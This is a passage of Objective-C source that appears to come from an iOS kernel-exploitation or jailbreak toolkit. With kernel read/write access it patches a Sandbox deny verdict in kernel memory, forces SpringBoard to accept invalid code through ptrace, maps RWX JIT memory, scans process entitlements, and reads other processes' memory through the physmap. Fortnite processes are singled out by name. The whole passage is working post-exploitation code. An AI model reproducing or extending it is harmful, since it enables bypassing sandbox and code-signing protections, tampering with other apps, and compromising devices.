            /* Confirm the target is parked: kernel SP and the saved LR word
             * must not move across a short interval. */
            uint64_t lr1 = 0, lr2 = 0, kspRaw2 = 0;
            (void)EPRead(kernel, slot, &lr1, 8);
            usleep(15000);
            (void)EPRead(kernel, kstack + 0x60, &kspRaw2, 8);
            (void)EPRead(kernel, slot, &lr2, 8);
            if (lr1 != lr2 || EPNormalizePointer(kspRaw2) != ksp) continue;
            /* sb_event saved caller's x19 at slot-0x10 (args struct pointer).
             * Caller's result qword is at caller_sp+0x18 = slot+0x20. */
            uint64_t resultAddr = slot + 0x20;
            uint64_t savedX19 = 0;
            (void)EPRead(kernel, slot - 0x10, &savedX19, 8);
            uint64_t argsPtr = EPNormalizePointer(savedX19);
            uint64_t denyAddr = 0, denyBefore = 0, denyAfter = ~0ULL;
            if (EPIsKernelPointer(argsPtr) && (argsPtr & 0x3fffULL) >= 0xb0) {
                denyAddr = argsPtr + 0xa0;
                (void)EPRead(kernel, denyAddr, &denyBefore, 4);
            }
            uint64_t resBefore = 0, resAfter = ~0ULL;
            (void)EPRead(kernel, resultAddr, &resBefore, 8);
            uint64_t zero = 0;
            BOOL wroteRes = [kernel writeBuffer:resultAddr input:&zero size:8];
            (void)EPRead(kernel, resultAddr, &resAfter, 8);
            BOOL wroteDeny = NO;
            if (denyAddr && (uint32_t)denyBefore != 0) {
                uint32_t z32 = 0;
                wroteDeny = [kernel writeBuffer:denyAddr input:&z32 size:4];
                (void)EPRead(kernel, denyAddr, &denyAfter, 4);
            } else {
                denyAfter = denyBefore;
            }
            patched = YES;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSBLOCK hit attempt=%d idx=%d lrRaw=0x%llx lr=0x%llx "
                @"slot=0x%llx ksp=0x%llx resultAddr=0x%llx resBefore=0x%llx "
                @"resAfter=0x%llx wroteRes=%d args=0x%llx denyAddr=0x%llx "
                @"denyBefore=0x%llx denyAfter=0x%llx wroteDeny=%d",
                attempt + 1, which, (unsigned long long)lrRaw,
                (unsigned long long)EPNormalizePointer(lrRaw),
                (unsigned long long)slot, (unsigned long long)ksp,
                (unsigned long long)resultAddr,
                (unsigned long long)resBefore, (unsigned long long)resAfter,
                wroteRes, (unsigned long long)argsPtr,
                (unsigned long long)denyAddr,
                (unsigned long long)denyBefore,
                (unsigned long long)denyAfter, wroteDeny]);
        }
    }
    if (buf) free(buf);
    if (!patched) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSBLOCK nohit attempts=%u", attempts]);
    }
    {
        uint64_t zero = 0;
        (void)[kernel writeBuffer:ctx->msgAddr input:&zero size:8];
        uint32_t lw = [kernel read32OrZero:ctx->lockAddr + 8];
        uint32_t cleared = lw & ~0x10000u;
        (void)[kernel writeBuffer:ctx->lockAddr + 8 input:&cleared size:4];
        uint32_t back = [kernel read32OrZero:ctx->lockAddr + 8];
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSBLOCK unlock lw=0x%x -> 0x%x back=0x%x patched=%d",
            lw, cleared, back, patched]);
    }
    return NULL;
}

/* Remote self-trace from inside SpringBoard: SpringBoard's own thread calls
 * ptrace(PT_TRACE_ME), so cs_allow_invalid(current proc == SpringBoard) uses
 * SpringBoard's task->map directly. The only gate is the Sandbox system-debug
 * denial evaluated with launchd's creds; we park it on the armed reporting
 * lock and zero the verdict with EPSBLockHelper. */
BOOL TCExecSpringBoardSelfTraceProbe(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(230, @"KRW is not ready");
        return NO;
    }
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!sb || !sb.procAddress) {
        if (error) *error = EPError(231, @"SpringBoard not found");
        return NO;
    }
    uint64_t sbProc = sb.procAddress;
    uint32_t lflagOff = gEPLFlagOffset;
    if (!lflagOff) lflagOff = 0x448;
    uint64_t targetThread = krw_duo_general_target_thread();
    if (!EPIsKernelPointer(targetThread)) {
        if (error) *error = EPError(232, @"Duo target thread unavailable");
        return NO;
    }
    uint32_t lfBefore = [kernel read32OrZero:sbProc + lflagOff];
    uint64_t lockAddr = 0xfffffe000b855000ULL + kernel.kernelSlide;
    uint64_t msgAddr = lockAddr + 0x20;
    uint32_t lw = [kernel read32OrZero:lockAddr + 8];
    uint32_t nw = lw | 0x00410000u;
    uint64_t zero = 0;
    (void)[kernel writeBuffer:msgAddr input:&zero size:8];
    BOOL wrote = [kernel writeBuffer:lockAddr + 8 input:&nw size:4];
    uint32_t back = [kernel read32OrZero:lockAddr + 8];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSBTRACE lock addr=0x%llx msg=0x%llx lw=0x%x nw=0x%x "
        @"wrote=%d back=0x%x thread=0x%llx sbProc=0x%llx lflag=0x%x",
        (unsigned long long)lockAddr, (unsigned long long)msgAddr, lw, nw,
        wrote, back, (unsigned long long)targetThread,
        (unsigned long long)sbProc, lfBefore]);
    if (wrote && back == nw) {
        gEPSBLockCtx.targetThread = targetThread;
        gEPSBLockCtx.lockAddr = lockAddr;
        gEPSBLockCtx.msgAddr = msgAddr;
        gEPSBLockCtx.slide = kernel.kernelSlide;
        gEPSBLockCtx.stop = 0;
        int pr = pthread_create(&gEPSBLockThread, NULL, EPSBLockHelper,
                                &gEPSBLockCtx);
        gEPSBLockThreadStarted = (pr == 0);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSBTRACE helper pthread_create=%d", pr]);
    }
    uint64_t ptraceArgs[8] = {0, 0, 0, 0, 0, 0, 0, 0};
    uint64_t ptraceRet = ~0ULL;
    NSError *ptraceErr = nil;
    BOOL callOK = krw_duo_general_call_name("ptrace", ptraceArgs,
                                            &ptraceRet, &ptraceErr);
    gEPSBLockCtx.stop = 1;
    if (gEPSBLockThreadStarted) {
        pthread_join(gEPSBLockThread, NULL);
        gEPSBLockThreadStarted = NO;
    }
    uint64_t allows = 0;
    BOOL allowsOK = EPReadProcTXMAllows(kernel, sbProc, &allows);
    uint32_t lfAfter = [kernel read32OrZero:sbProc + lflagOff];
    uint32_t lfClear = lfAfter & ~(0x2000u | 0x400u | 0x800u);
    if (lfClear != lfAfter)
        (void)[kernel writeBuffer:sbProc + lflagOff input:&lfClear size:4];
    uint32_t lfFinal = [kernel read32OrZero:sbProc + lflagOff];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSBTRACE result callOK=%d ret=0x%llx err=%@ allowsOK=%d "
        @"allows=0x%llx bit0=%llu lflag 0x%x->0x%x->0x%x",
        callOK, (unsigned long long)ptraceRet,
        ptraceErr.localizedDescription ?: @"none", allowsOK,
        (unsigned long long)allows, (unsigned long long)(allows & 1),
        lfBefore, lfAfter, lfFinal]);
    if (!allowsOK || (allows & 1) == 0) {
        if (error) *error = EPError(233, [NSString stringWithFormat:
            @"SpringBoard allowsInvalidCode not set (callOK=%d ret=0x%llx "
            @"allows=0x%llx)", callOK, (unsigned long long)ptraceRet,
            (unsigned long long)allows]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"sbSelfTrace ret=0x%llx allows=0x%llx",
        (unsigned long long)ptraceRet, (unsigned long long)allows];
    return YES;
}

static void EPJitDumpTXM(TCKernel *kernel, uint64_t pmap, const char *tag,
                         uint64_t *wordsOut, int count) {
    uint64_t txmRaw = 0;
    if (!EPRead(kernel, pmap + 0x88, &txmRaw, 8)) return;
    uint64_t txm = EPNormalizePointer(txmRaw);
    if (!EPIsValidKernelVA(txm)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPJIT %s txm invalid raw=0x%llx", tag,
            (unsigned long long)txmRaw]);
        return;
    }
    NSMutableString *sb = [NSMutableString string];
    for (int i = 0; i < count; ++i) {
        uint64_t v = 0;
        (void)EPRead(kernel, txm + (uint64_t)i * 8, &v, 8);
        if (wordsOut) wordsOut[i] = v;
        [sb appendFormat:@"%02x:%016llx ", i * 8, (unsigned long long)v];
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPJIT %s txm=0x%llx %@", tag, (unsigned long long)txm, sb]);
}

BOOL TCExecSpringBoardJITProbe(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(240, @"KRW is not ready");
        return NO;
    }
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!sb || !sb.procAddress) {
        if (error) *error = EPError(241, @"SpringBoard not found");
        return NO;
    }
    uint64_t sbTask = EPTaskForProc(kernel, sb.procAddress, NULL);
    uint64_t sbMap = sbTask ? EPMapForTask(kernel, sbTask) : 0;
    uint64_t pmapRaw = 0, pmap = 0;
    if (sbMap) (void)EPRead(kernel, sbMap + 0x58, &pmapRaw, 8);
    pmap = EPNormalizePointer(pmapRaw);
    if (!EPIsValidKernelVA(pmap)) {
        if (error) *error = EPError(242, @"SpringBoard pmap unavailable");
        return NO;
    }
    uint64_t before[16] = {0}, after[16] = {0};
    EPJitDumpTXM(kernel, pmap, "before", before, 16);

    uint64_t zeroArgs[8] = {0, 0, 0, 0, 0, 0, 0, 0};
    uint64_t errPtr = 0;
    NSError *e = nil;
    BOOL errSym = krw_duo_general_call_name("__error", zeroArgs, &errPtr, &e);
    int zeroErrno = 0;
    if (errSym && errPtr) {
        (void)krw_duo_general_write(errPtr, &zeroErrno, sizeof(zeroErrno), &e);
    }
    uint64_t jitArgs[8] = {0, 0x4000, 7 /* RWX */, 0x1802 /* PRIVATE|ANON|JIT */,
        (uint64_t)-1, 0, 0, 0};
    uint64_t jitRet = 0;
    NSError *jitErr = nil;
    EPMsgbuf snap = EPMsgbufSnapshot(kernel);
    BOOL jitOK = krw_duo_general_call_name("mmap", jitArgs, &jitRet, &jitErr);
    EPLogMsgbufDelta(kernel, snap, @"EPJIT_MMAP");
    int remoteErrno = -999;
    if (errSym && errPtr) {
        (void)krw_duo_general_read(errPtr, &remoteErrno,
                                   sizeof(remoteErrno), &e);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPJIT mmap MAP_JIT callOK=%d ret=0x%llx errno=%d errSym=%d "
        @"errPtr=0x%llx err=%@",
        jitOK, (unsigned long long)jitRet, remoteErrno, errSym,
        (unsigned long long)errPtr,
        (jitErr ? jitErr.localizedDescription : @"none")]);
    EPJitDumpTXM(kernel, pmap, "after", after, 16);
    for (int i = 0; i < 16; ++i) {
        if (before[i] != after[i]) {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPJIT txm diff +0x%x: 0x%llx -> 0x%llx", i * 8,
                (unsigned long long)before[i],
                (unsigned long long)after[i]]);
        }
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"mmapJIT ok=%d ret=0x%llx errno=%d",
        jitOK, (unsigned long long)jitRet, remoteErrno];
    return YES;
}

void TCExecDumpProcEntitlements(TCKernel *kernel, uint64_t proc,
                                   NSString *tag) {
    if (!kernel.ready || !proc) return;
    uint64_t procRO = 0, cred = 0, crLabel = 0, ent = 0;
    if (!EPRead(kernel, proc + 0x18, &procRO, 8)) return;
    procRO = EPNormalizePointer(procRO);
    if (!EPRead(kernel, procRO + 0x30, &cred, 8)) return;
    cred = EPNormalizePointer(cred);
    if (!EPRead(kernel, cred + 0x78, &crLabel, 8)) return;
    crLabel = EPNormalizePointer(crLabel);
    if (!EPRead(kernel, crLabel + 8, &ent, 8)) return;
    ent = EPNormalizePointer(ent);
    if (!EPIsKernelPointer(ent)) return;
    uint64_t q[4] = {0};
    if (!EPRead(kernel, ent, q, sizeof(q))) return;
    uint64_t state = EPNormalizePointer(q[2]);
    if (!EPIsKernelPointer(state)) return;
    uint8_t st[0x80] = {0};
    if (!EPRead(kernel, state, st, sizeof(st))) return;
    uint64_t w[8] = {0};
    memcpy(w, st + 0x08, sizeof(w));
    uint64_t blob = EPNormalizePointer(w[5]);
    uint64_t blobEnd = EPNormalizePointer(w[6]);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"ENTDUMP %@ proc=0x%llx ro=0x%llx cred=0x%llx label=0x%llx "
        @"ent=0x%llx state=0x%llx blob=0x%llx end=0x%llx",
        tag, (unsigned long long)proc, (unsigned long long)procRO,
        (unsigned long long)cred, (unsigned long long)crLabel,
        (unsigned long long)ent, (unsigned long long)state,
        (unsigned long long)blob, (unsigned long long)blobEnd]);
    if (!EPIsKernelPointer(blob) || blobEnd <= blob ||
        blobEnd - blob > 0x40000ULL) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"ENTDUMP %@ blob range invalid", tag]);
        return;
    }
    size_t len = (size_t)(blobEnd - blob);
    const uint8_t *buf = malloc(len);
    if (!buf) return;
    BOOL ok = YES;
    for (size_t off = 0; off < len; off += 0x1000) {
        size_t chunk = len - off > 0x1000 ? 0x1000 : len - off;
        if (!EPRead(kernel, blob + off, (void *)(buf + off), chunk)) {
            ok = NO;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"ENTDUMP %@ read failed at +0x%zx", tag, off]);
            break;
        }
    }
    if (ok) {
        const char *keys[] = {
            "get-task-allow", "task_for_pid-allow",
            "com.apple.system-task-ports", "dynamic-codesigning",
            "research.com.apple.license-to-operate", "platform-application",
            "com.apple.private.security.no-sandbox"
        };
        NSMutableString *found = [NSMutableString string];
        for (size_t k = 0; k < sizeof(keys) / sizeof(keys[0]); ++k) {
            size_t klen = strlen(keys[k]);
            BOOL hit = NO;
            for (size_t i = 0; i + klen <= len; ++i) {
                if (memcmp(buf + i, keys[k], klen) == 0) { hit = YES; break; }
            }
            if (hit) [found appendFormat:@"%s ", keys[k]];
        }
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"ENTDUMP %@ blobLen=0x%zx ok=%d found=[%@]", tag, len, ok,
            found]);
    }
    free(buf);
}

/* Cross-process user-memory read probe: walk the target task's vm_map and
 * translate executable/writable entries through its pmap + physmap alias.
 * Safe: only kernel reads of validated KVA and physmap aliases. */
static void EPProcMemProbe(TCKernel *kernel, uint64_t proc, const char *label) {
    if (!kernel.ready || !proc) return;
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, proc, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    uint64_t pmapRaw = 0, pmap = 0;
    if (map) (void)EPRead(kernel, map + 0x58, &pmapRaw, 8);
    pmap = EPNormalizePointer(pmapRaw);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMEM %s proc=0x%llx task=0x%llx map=0x%llx pmap=0x%llx",
        label, (unsigned long long)proc, (unsigned long long)task,
        (unsigned long long)map, (unsigned long long)pmap]);
    if (!EPIsValidKernelVA(map) || !EPIsValidKernelVA(pmap)) return;
    uint64_t h0 = 0, h1 = 0;
    (void)EPRead(kernel, map + 0x00, &h0, 8);
    (void)EPRead(kernel, map + 0x08, &h1, 8);
    /* Probe a few fixed user VAs first (shared cache + typical main binary
     * bases); independent of the vm_map walk cost. */
    {
        uint64_t fixedVAs[6] = {0x100000000ULL, 0x102000000ULL,
            0x104000000ULL, 0x180000000ULL, 0x1a0000000ULL,
            0x1c0000000ULL};
        for (int k = 0; k < 6; ++k) {
            uint64_t va = fixedVAs[k];
            uint64_t pa = 0, leaf = 0;
            if (EPUserVAToPA(kernel, pmap, va, &pa, &leaf)) {
                uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
                uint8_t buf[16] = {0};
                BOOL ok = alias &&
                    EPRead(kernel, alias + (va & 0x3fffULL), buf, 16);
                uint32_t w0 = 0, w1 = 0;
                memcpy(&w0, buf, 4);
                memcpy(&w1, buf + 4, 4);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPMEM %s fva=0x%llx pa=0x%llx read=%d w0=0x%08x "
                    @"w1=0x%08x",
                    label, (unsigned long long)va, (unsigned long long)pa,
                    ok, w0, w1]);
            } else {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPMEM %s fva=0x%llx unmapped", label,
                    (unsigned long long)va]);
            }
        }
    }
    uint64_t entry = EPNormalizePointer(h0);
    int shown = 0, execChecked = 0, rwChecked = 0, scanned = 0;
    for (int i = 0; i < 300 && EPIsValidKernelVA(entry) && entry != map &&
         (entry & 7) == 0; ++i) {
        uint8_t raw[0x40] = {0};
        if (!EPRead(kernel, entry, raw, 0x40)) break;
        uint64_t nextRaw = 0, start = 0, end = 0;
        uint32_t flags = 0;
        memcpy(&nextRaw, raw + 0x08, 8);
        memcpy(&start, raw + 0x10, 8);
        memcpy(&end, raw + 0x18, 8);
        memcpy(&flags, raw + 0x38, 4);
        if (start >= end || end > 0x100000000000ULL) break;
        scanned++;
        uint32_t prot = (flags & 0x70) >> 4;
        uint32_t maxprot = (flags & 0xf00) >> 8;
        if (shown < 10) {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPMEM %s entry=0x%llx start=0x%llx end=0x%llx prot=%u "
                @"max=%u flags=0x%x",
                label, (unsigned long long)entry, (unsigned long long)start,
                (unsigned long long)end, prot, maxprot, flags]);
            shown++;
        }
        if ((prot & 4) && execChecked < 5) {
            uint64_t pageVA = start & ~0x3fffULL;
            uint64_t pa = 0, leaf = 0;
            if (EPUserVAToPA(kernel, pmap, pageVA, &pa, &leaf)) {
                uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
                uint8_t buf[16] = {0};
                BOOL ok = alias &&
                    EPRead(kernel, alias + (start & 0x3fffULL), buf, 16);
                uint32_t w0 = 0, w1 = 0;
                memcpy(&w0, buf, 4);
                memcpy(&w1, buf + 4, 4);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPMEM %s exec va=0x%llx pa=0x%llx leaf=0x%llx "
                    @"alias=0x%llx read=%d w0=0x%08x w1=0x%08x",
                    label, (unsigned long long)start, (unsigned long long)pa,
                    (unsigned long long)leaf, (unsigned long long)alias,
                    ok, w0, w1]);
            } else {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPMEM %s exec va=0x%llx walk failed",
                    label, (unsigned long long)start]);
            }
            execChecked++;
        }
        if ((prot & 2) && rwChecked < 3) {
            uint64_t pageVA = start & ~0x3fffULL;
            uint64_t pa = 0, leaf = 0;
            if (EPUserVAToPA(kernel, pmap, pageVA, &pa, &leaf)) {
                uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
                uint64_t apte = 0;
                BOOL aok = alias && EPKernelLeafInfo(kernel, alias, &apte);
                BOOL aw = aok && (((apte >> 7) & 1) == 0);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPMEM %s rw va=0x%llx pa=0x%llx leaf=0x%llx "
                    @"alias=0x%llx apte=0x%llx aliasOK=%d aliasWritable=%d",
                    label, (unsigned long long)start, (unsigned long long)pa,
                    (unsigned long long)leaf, (unsigned long long)alias,
                    (unsigned long long)apte, aok, aw]);
            } else {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPMEM %s rw va=0x%llx walk failed",
                    label, (unsigned long long)start]);
            }
            rwChecked++;
        }
        uint64_t next = EPNormalizePointer(nextRaw);
        if (!EPIsValidKernelVA(next) || next == entry || next == map ||
            (next & 7) != 0)
            break;
        entry = next;
        if (execChecked >= 3 && rwChecked >= 2) break;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMEM %s done scanned=%d execChecked=%d rwChecked=%d",
        label, scanned, execChecked, rwChecked]);
}

static BOOL EPReadUserMem(TCKernel *kernel, uint64_t pmap, uint64_t va,
                          void *out, size_t size) {
    uint8_t *dst = (uint8_t *)out;
    size_t done = 0;
    while (done < size) {
        uint64_t cur = va + done;
        uint64_t page = cur & ~0x3fffULL;
        size_t off = (size_t)(cur & 0x3fffULL);
        uint64_t pa = 0, leaf = 0;
        if (!EPUserVAToPA(kernel, pmap, page, &pa, &leaf)) return NO;
        uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
        if (!alias) return NO;
        size_t chunk = 0x4000 - off;
        if (chunk > size - done) chunk = size - done;
        if (!EPRead(kernel, alias + off, dst + done, chunk)) return NO;
        done += chunk;
    }
    return YES;
}

static void EPDumpMachoHeader(TCKernel *kernel, uint64_t pmap, uint64_t base,
                              const char *label) {
    uint8_t hdr[0x4000] = {0};
    if (!EPReadUserMem(kernel, pmap, base, hdr, sizeof(hdr))) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMACHO %s base=0x%llx read failed", label,
            (unsigned long long)base]);
        return;
    }
    uint32_t magic = 0, cputype = 0, ncmds = 0, sizeofcmds = 0;
    memcpy(&magic, hdr, 4);
    memcpy(&cputype, hdr + 4, 4);
    memcpy(&ncmds, hdr + 16, 4);
    memcpy(&sizeofcmds, hdr + 20, 4);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMACHO %s base=0x%llx magic=0x%x cpu=0x%x ncmds=%u sizeofcmds=%u",
        label, (unsigned long long)base, magic, cputype, ncmds, sizeofcmds]);
    if (magic != 0xfeedfacf) return;
    size_t off = 32;
    size_t cmdEnd = off + sizeofcmds;
    if (cmdEnd > sizeof(hdr)) cmdEnd = sizeof(hdr);
    for (uint32_t i = 0; i < ncmds && off + 8 <= cmdEnd; ++i) {
        uint32_t cmd = 0, cmdsize = 0;
        memcpy(&cmd, hdr + off, 4);
        memcpy(&cmdsize, hdr + off + 4, 4);
        if (cmdsize < 8 || off + cmdsize > sizeof(hdr)) break;
        if (cmd == 0x19 && cmdsize >= 0x48) {
            char seg[17] = {0};
            memcpy(seg, hdr + off + 8, 16);
            uint64_t vmaddr = 0, vmsize = 0, fileoff = 0, filesize = 0;
            uint32_t maxprot = 0, initprot = 0, nsects = 0;
            memcpy(&vmaddr, hdr + off + 0x18, 8);
            memcpy(&vmsize, hdr + off + 0x20, 8);
            memcpy(&fileoff, hdr + off + 0x28, 8);
            memcpy(&filesize, hdr + off + 0x30, 8);
            memcpy(&maxprot, hdr + off + 0x38, 4);
            memcpy(&initprot, hdr + off + 0x3c, 4);
            memcpy(&nsects, hdr + off + 0x40, 4);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPMACHO %s seg=%s vmaddr=0x%llx vmsize=0x%llx "
                @"fileoff=0x%llx filesize=0x%llx init=%u max=%u nsects=%u",
                label, seg, (unsigned long long)vmaddr,
                (unsigned long long)vmsize, (unsigned long long)fileoff,
                (unsigned long long)filesize, initprot, maxprot, nsects]);
        } else if (cmd == 0x1b && cmdsize >= 24) {
            NSMutableString *u = [NSMutableString string];
            for (int k = 0; k < 16; ++k)
                [u appendFormat:@"%02x", hdr[off + 8 + k]];
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPMACHO %s uuid=%@", label, u]);
        }
        off += cmdsize;
    }
}

static void EPFortniteMacho(TCKernel *kernel, uint64_t proc) {
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, proc, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    uint64_t pmapRaw = 0, pmap = 0;
    if (map) (void)EPRead(kernel, map + 0x58, &pmapRaw, 8);
    pmap = EPNormalizePointer(pmapRaw);
    if (!EPIsValidKernelVA(map) || !EPIsValidKernelVA(pmap)) return;
    uint64_t h0 = 0;
    (void)EPRead(kernel, map + 0x00, &h0, 8);
    uint64_t entry = EPNormalizePointer(h0);
    for (int i = 0; i < 300 && EPIsValidKernelVA(entry) && entry != map &&
         (entry & 7) == 0; ++i) {
        uint64_t raw[5] = {0};
        if (!EPRead(kernel, entry, raw, 0x28)) break;
        uint64_t nextRaw = raw[1], start = raw[2], end = raw[3];
        uint64_t flagsWord = 0;
        if (!EPRead(kernel, entry + 0x38, &flagsWord, 8)) break;
        uint32_t flags = (uint32_t)flagsWord;
        if (start >= end || end > 0x100000000000ULL) break;
        uint32_t prot = (flags & 0x70) >> 4;
        if (prot & 4) {
            uint8_t m[4] = {0};
            if (EPReadUserMem(kernel, pmap, start, m, 4)) {
                uint32_t magic = 0;
                memcpy(&magic, m, 4);
                if (magic == 0xfeedfacf) {
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"EPFORT main base=0x%llx end=0x%llx entry=0x%llx",
                        (unsigned long long)start, (unsigned long long)end,
                        (unsigned long long)entry]);
                    EPDumpMachoHeader(kernel, pmap, start, "Fortnite");
                    return;
                }
            }
        }
        uint64_t next = EPNormalizePointer(nextRaw);
        if (!EPIsValidKernelVA(next) || next == entry || next == map ||
            (next & 7) != 0)
            break;
        entry = next;
    }
    TCTweakCoreWatcherLog(@"EPFORT main Mach-O not found in first 300 entries");
}

static void EPFortniteProbe(TCKernel *kernel) {
    NSArray *all = [TCProcess.shared allProcesses];
    TCProcessInfo *sb = nil;
    TCProcessInfo *fort = nil;
    NSMutableString *hits = [NSMutableString string];
    for (TCProcessInfo *pi in all) {
        NSString *n = pi.name ?: @"";
        NSString *ln = n.lowercaseString;
        if ([n isEqualToString:@"SpringBoard"]) sb = pi;
        if ([ln containsString:@"fortnite"] || [ln containsString:@"epic"]) {
            if (!fort) fort = pi;
            if (hits.length < 200)
                [hits appendFormat:@"%@(%d) ", n, pi.pid];
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPFORT scan procs=%lu hits=[%@] fort=%@(%d) sb=%d",
        (unsigned long)all.count, hits, fort.name ?: @"-",
        fort ? fort.pid : -1, sb != nil]);
    if (fort && fort.procAddress) {
        EPProcMemProbe(kernel, fort.procAddress, "Fortnite");
        EPFortniteMacho(kernel, fort.procAddress);
    }
    if (sb && sb.procAddress)
        EPProcMemProbe(kernel, sb.procAddress, "SpringBoard");
}

static uint64_t EPReconParseHex(NSString *s) {
    const char *c = s.UTF8String ?: "";
    return strtoull(c, NULL, 16);
}

static TCProcessInfo *EPReconFindProcess(NSString *who) {
    if (!who.length) return nil;
    const char *c = who.UTF8String;
    char *end = NULL;
    long pidv = strtol(c, &end, 10);
    if (end && *end == 0 && pidv > 1) {
        TCProcessInfo *pi = [TCProcess.shared processForPID:(pid_t)pidv];
        if (pi) return pi;
    }
    TCProcessInfo *exact = [TCProcess.shared processNamed:who];
    if (exact) return exact;
    NSString *needle = who.lowercaseString;
    TCProcessInfo *best = nil;
    for (TCProcessInfo *pi in [TCProcess.shared allProcesses]) {
        NSString *ln = (pi.name ?: @"").lowercaseString;
        if ([ln isEqualToString:needle]) return pi;
        if (!best && ln.length && [ln containsString:needle]) best = pi;
    }
    return best;
}

static BOOL EPReconProcMap(TCKernel *kernel, TCProcessInfo *pi,
                           uint64_t *mapOut, uint64_t *pmapOut) {
    if (!pi || !pi.procAddress) return NO;
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, pi.procAddress, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!EPIsValidKernelVA(map)) return NO;
    uint64_t pmapRaw = 0;
    if (!EPRead(kernel, map + 0x58, &pmapRaw, 8)) return NO;
    uint64_t pmap = EPNormalizePointer(pmapRaw);
    if (!EPIsValidKernelVA(pmap)) return NO;
    if (mapOut) *mapOut = map;
    if (pmapOut) *pmapOut = pmap;
    return YES;
}

/* Quiet user-VA walk for recon (no EPTP log lines per page). */
static BOOL EPReconUserVAToPA(TCKernel *kernel, uint64_t pmap, uint64_t va,
                              uint64_t *paOut, uint64_t *leafOut) {
    if (!pmap || !paOut) return NO;
    uint64_t tteRaw = 0, ttep = 0;
    if (!EPRead(kernel, pmap, &tteRaw, 8) ||
        !EPRead(kernel, pmap + 8, &ttep, 8)) return NO;
    uint64_t rootVA = EPNormalizePointer(tteRaw);
    if (!EPIsKernelPointer(rootVA)) {
        rootVA = EPPhysToVA(kernel, ttep & 0x0000ffffffffc000ULL);
    }
    if (!EPIsKernelPointer(rootVA)) return NO;
    uint64_t l2 = (va >> 25) & 0x7ffULL;
    uint64_t l3 = (va >> 14) & 0x7ffULL;
    uint64_t idx6 = (va >> 36) & 0x3fULL;
    uint64_t idx11 = (va >> 36) & 0x7ffULL;
    uint64_t candidates[2] = { idx6, idx11 };
    uint64_t e1 = 0;
    BOOL haveE1 = NO;
    for (int i = 0; i < 2; ++i) {
        if (i == 1 && candidates[1] == candidates[0]) break;
        uint64_t entry = 0;
        if (!EPRead(kernel, rootVA + candidates[i] * 8, &entry, 8)) continue;
        if ((entry & 3) == 1 || (entry & 3) == 3) {
            e1 = entry;
            haveE1 = YES;
            break;
        }
    }
    if (!haveE1) return NO;
    if ((e1 & 3) == 1) {
        *paOut = (e1 & 0x0000fff000000000ULL) | (va & ((1ULL << 36) - 1));
        if (leafOut) *leafOut = e1;
        return YES;
    }
    uint64_t t2 = EPPhysToVA(kernel, e1 & 0x0000ffffffffc000ULL);
    uint64_t e2 = 0;
    if (!t2 || !EPRead(kernel, t2 + l2 * 8, &e2, 8)) return NO;
    if ((e2 & 3) == 1) {
        *paOut = (e2 & 0x0000fffffe000000ULL) | (va & ((1ULL << 25) - 1));
        if (leafOut) *leafOut = e2;
        return YES;
    }
    if ((e2 & 3) != 3) return NO;
    uint64_t t3 = EPPhysToVA(kernel, e2 & 0x0000ffffffffc000ULL);
    uint64_t e3 = 0;
    if (!t3 || !EPRead(kernel, t3 + l3 * 8, &e3, 8)) return NO;
    if ((e3 & 3) != 3) return NO;
    *paOut = (e3 & 0x0000ffffffffc000ULL) | (va & 0x3fffULL);
    if (leafOut) *leafOut = e3;
    return YES;
}

static NSString *EPReconReadMem(TCKernel *kernel, uint64_t pmap, uint64_t va,
                                uint64_t size, NSString *outPath) {
    if (size == 0 || size > (96ULL << 20))
        return @"ERR R size out of range (max 0x6000000)";
    NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)size];
    if (!data) return @"ERR R alloc failed";
    uint8_t *buf = data.mutableBytes;
